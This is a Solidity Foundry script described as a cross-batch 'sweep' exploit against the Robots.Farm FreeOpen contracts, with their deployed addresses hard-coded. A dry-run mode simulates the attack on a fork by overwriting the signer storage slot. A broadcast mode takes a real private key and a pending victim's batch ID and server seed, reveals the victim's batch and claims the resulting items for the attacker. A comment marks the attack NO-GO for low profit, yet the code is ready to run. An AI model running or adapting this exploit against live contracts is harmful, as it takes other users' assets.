// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function prank(address msgSender) external;
    function startPrank(address msgSender, address txOrigin) external;
    function stopPrank() external;
    function store(address target, bytes32 slot, bytes32 value) external;
    function sign(uint256 privateKey, bytes32 digest) external returns (uint8 v, bytes32 r, bytes32 s);
    function addr(uint256 privateKey) external returns (address);
    function envUint(string calldata name) external view returns (uint256);
    function envOr(string calldata name, uint256 defaultValue) external view returns (uint256);
    function envOr(string calldata name, bool defaultValue) external view returns (bool);
    function envOr(string calldata name, address defaultValue) external view returns (address);
    function envString(string calldata name) external view returns (string memory);
}

interface IFarm {
    function commitDigest(uint256 batchId, bytes32 h) external view returns (bytes32);
    function revealBatch(uint256 batchId, bytes32 serverSeed) external;
    function batches(uint256) external view returns (address player, uint256 crateId, bytes32 playerSeed, bytes32 h, uint256 n, bool revealed);
    function pendingCount(address p) external view returns (uint256);
}

interface IFreeOpen {
    function open(uint256 batchId, uint256 crateId, bytes32 playerSeed, bytes32 h, bytes calldata sig) external;
    function revealAndClaim(uint256 batchId, bytes32 serverSeed, uint256[] calldata ids) external;
    function batchUser(uint256) external view returns (address);
    function paused() external view returns (bool);
}

interface IItems {
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

/// @notice EX-149 Robots.Farm FreeOpen cross-batch sweep template.
/// Default dry-run simulates the deployed-code exploit locally on an RPC fork with a synthetic
/// victim batch (cheatcodes only, no broadcast). Broadcast mode requires env variables with a
/// real pending victim batchId/serverSeed and own batch; verdict is NO-GO (<$5 net).
contract RobotsFarmSweep {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant FREE = 0x76F6DAb224225Ab5F9c7a5C5F14BC34af08aDd29;
    address constant FARM = 0x8F0A83Ef95c253FcEd8fEdC440e70fF378155830;
    address constant ITEMS = 0xb9754377F3F07d2750F41B4f5A72792d0F1D24f0;
    address constant VICTIM = address(0xCAFE);
    address constant ATTACKER = address(0xBEEF);

    event Status(address attacker, uint256 itemCount, uint256 firstItem, uint256 attackerBal, uint256 freeOpenBal);

    function _openBatch(uint256 pk, uint256 batchId, uint256 crateId, bytes32 playerSeed, bytes32 serverSeed, address opener) internal {
        bytes32 h = keccak256(abi.encodePacked(serverSeed));
        bytes32 digest = IFarm(FARM).commitDigest(batchId, h);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);
        vm.prank(opener);
        IFreeOpen(FREE).open(batchId, crateId, playerSeed, h, sig);
    }

    function _parseIds(string memory s) internal pure returns (uint256[] memory) {
        bytes memory b = bytes(s);
        uint256[] memory tmp = new uint256[](64);
        uint256 n = 0;
        uint256 cur = 0;
        bool inNum = false;
        for (uint256 i = 0; i < b.length; i++) {
            bytes1 ch = b[i];
            if (ch >= bytes1("0") && ch <= bytes1("9")) {
                cur = cur * 10 + (uint8(ch) - 48);
                inNum = true;
            } else if (inNum) {
                if (n < tmp.length) tmp[n++] = cur;
                cur = 0;
                inNum = false;
            }
        }
        if (inNum && n < tmp.length) tmp[n++] = cur;
        uint256[] memory out = new uint256[](n);
        for (uint256 i = 0; i < n; i++) out[i] = tmp[i];
        return out;
    }

    function run() external {
        bool dry = vm.envOr("DRY_RUN", true);
        require(!IFreeOpen(FREE).paused(), "ABORT: FreeOpen paused");

        if (dry) {
            // Local fork simulation only: create synthetic pending victim batch with test keeper key.
            uint256 pkTest = uint256(keccak256("w2-g33-robotsfarm-signer"));
            vm.store(FARM, bytes32(uint256(0x15)), bytes32(uint256(uint160(vm.addr(pkTest)))));
            uint256 victimBid = 11111111111111;
            uint256 ownBid = 22222222222222;
            bytes32 pSeedV = bytes32(uint256(0xA11CE));
            bytes32 sSeedV = bytes32(uint256(0xB0B));
            bytes32 pSeedA = bytes32(uint256(0xC0DE));
            bytes32 sSeedA = bytes32(uint256(0xD00D));
            _openBatch(pkTest, victimBid, 3, pSeedV, sSeedV, VICTIM);
            vm.prank(ATTACKER);
            IFarm(FARM).revealBatch(victimBid, sSeedV);
            _openBatch(pkTest, ownBid, 0, pSeedA, sSeedA, ATTACKER);
            uint256[] memory ids = new uint256[](5);
            ids[0] = 1000000001;
            ids[1] = 1001000004;
            ids[2] = 1001000005;
            ids[3] = 1000000004;
            ids[4] = 1000000005;
            vm.prank(ATTACKER);
            IFreeOpen(FREE).revealAndClaim(ownBid, sSeedA, ids);
            emit Status(ATTACKER, ids.length, ids[0], IItems(ITEMS).balanceOf(ATTACKER, ids[0]), IItems(ITEMS).balanceOf(FREE, ids[0]));
            return;
        }

        uint256 pk = vm.envUint("PRIVATE_KEY");
        address who = vm.addr(pk);
        string memory stage = vm.envString("STAGE");
        bytes32 stageHash = keccak256(bytes(stage));
        vm.startBroadcast(pk);
        if (stageHash == keccak256("open")) {
            uint256 batchId = vm.envUint("OWN_BATCH_ID");
            uint256 crateId = vm.envOr("CRATE_ID", uint256(0));
            bytes32 playerSeed = bytes32(vm.envUint("OWN_PLAYER_SEED"));
            bytes32 h = bytes32(vm.envUint("OWN_H"));
            string memory sigStr = vm.envString("OWN_SIG");
            bytes memory sig = keccak256(bytes(sigStr)) == keccak256(bytes("")) ? bytes("") : _hex(sigStr);
            IFreeOpen(FREE).open(batchId, crateId, playerSeed, h, sig);
        } else {
            require(stageHash == keccak256("claim"), "ABORT: STAGE must be open or claim");
            uint256 ownBid = vm.envUint("OWN_BATCH_ID");
            bytes32 ownSeed = bytes32(vm.envUint("OWN_SERVER_SEED"));
            uint256 victimBid = vm.envUint("VICTIM_BATCH_ID");
            bytes32 victimSeed = bytes32(vm.envUint("VICTIM_SERVER_SEED"));
            uint256[] memory ids = _parseIds(vm.envString("IDS"));
            require(ids.length > 0, "ABORT: IDS empty");
            IFarm(FARM).revealBatch(victimBid, victimSeed);
            IFreeOpen(FREE).revealAndClaim(ownBid, ownSeed, ids);
        }
        vm.stopBroadcast();
        emit Status(who, 0, 0, 0, 0);
    }

    function _hex(string memory s) internal pure returns (bytes memory) {
        bytes memory b = bytes(s);
        require(b.length >= 2 && b[0] == "0" && b[1] == "x", "bad hex");
        bytes memory out = new bytes((b.length - 2) / 2);
        for (uint256 i = 0; i < out.length; i++) {
            out[i] = bytes1(_nib(b[2 + 2 * i]) * 16 + _nib(b[3 + 2 * i]));
        }
        return out;
    }
    function _nib(bytes1 c) internal pure returns (uint8) {
        if (c >= bytes1("0") && c <= bytes1("9")) return uint8(c) - 48;
        if (c >= bytes1("a") && c <= bytes1("f")) return uint8(c) - 87;
        if (c >= bytes1("A") && c <= bytes1("F")) return uint8(c) - 55;
        revert("bad nibble");
    }
}
